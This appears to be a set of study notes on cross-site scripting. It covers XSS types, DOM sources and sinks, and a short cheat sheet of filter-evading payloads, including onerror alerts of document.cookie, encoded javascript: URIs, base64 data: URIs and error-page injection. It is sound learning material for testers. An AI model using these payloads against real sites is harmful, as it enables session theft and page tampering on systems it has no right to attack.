# Description

XSS attacks occur when:
* Data enters a Web app through an untrusted source.
* The data is sent to a user without being validated.

# Stored, Reflected and DOM XSS
* Stored attacks are those where the injected script is permanently stored on the target servers
* Reflected attacks are those where the injected script is reflected off the web server
* DOM Based XSS is a form of XSS where the entire tainted data flow from source to sink takes place in the browser
  * TODO - understand DOM better

# DOM XSS

* DOM (Document Object Model) is a Javascript class that defines HTML elements as objects, supporting properties, methods and events. 
* DOM XSS happens when malicious input is inserted in the URL. 
* The difference between Reflected XSS and DOM XSS is that the payload for DOM XSS isn't shown in the source code.
* DOM XSS payload is embedded client-side, while Reflected XSS is embedded server-side. 
* DOM XSS can only be found at runtime or by checking the webpage's DOM. 


<b> Sources </b>

* Sources are entry point for user input brought into DOM.

**_Common Sources_**

* document.URL
* document.referrer
* document.documentURI
* document.baseURI
* location
* location.href
* location.search
* location.hash
* location.pathname
* window.location

<b> Sinks </b>

* The place where data depending from sources is used in a potentially malicious way. Location in which input can be executed in the DOM.

**_Common Sinks_**

* eval
* setTimeout
* setInterval
* document.write
* document.writeIn
* element.innerHTML
* HTMLButton.value
* Function
* setImmediate
* execScript
* crypto.generateCRMFRequest
* ScriptElement.src
* ScriptElement.textContent
* ScriptElement.innerText
* anyTag.onEventName

# XSS Payloads without script tags

```
<body onload=alert('test1')>

<b onmouseover=alert('Wufff!')>click me!</b>

<img src="http://url.to.file.which/not.exist" onerror=alert(document.cookie);>

<IMG SRC=j&#X41vascript:alert('test2')>

<META HTTP-EQUIV="refresh"
CONTENT="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgndGVzdDMnKTwvc2NyaXB0Pg">
```

Characters such as ```˂˃```, ```‹›```, ```≤≥```, ```＜＞```, may get mapped to ```<> ``` by a server and then not get encoded as ```&lt; &gt;```

# XSS via error page 

```http://testsite.test/file_which_not_exist```
Response: ```Not found: /file_which_not_exist```
Now we will try to force the error page to include our code:
```http://testsite.test/<script>alert("TEST");</script>```


# XSS via data
```
data:[mediatype][;base64],data

data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4=

<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4="></object>
```


# References
* https://www.owasp.org/index.php/Cross-site_Scripting_(XSS)
* https://www.owasp.org/index.php/Types_of_Cross-Site_Scripting#DOM_Based_XSS_.28AKA_Type-0.29
* https://www.owasp.org/index.php/Testing_for_Reflected_Cross_site_scripting_(OTG-INPVAL-001)
* https://www.owasp.org/index.php/Testing_for_Stored_Cross_site_scripting_(OTG-INPVAL-002)
* https://www.owasp.org/index.php/Testing_for_DOM-based_Cross_site_scripting_(OTG-CLIENT-001)
* https://www.owasp.org/index.php/Reviewing_Code_for_Cross-site_scripting
* https://www.owasp.org/index.php/Content_Spoofing
* https://www.owasp.org/index.php/DOM_Based_XSS
* https://github.com/wisec/domxsswiki/wiki/sources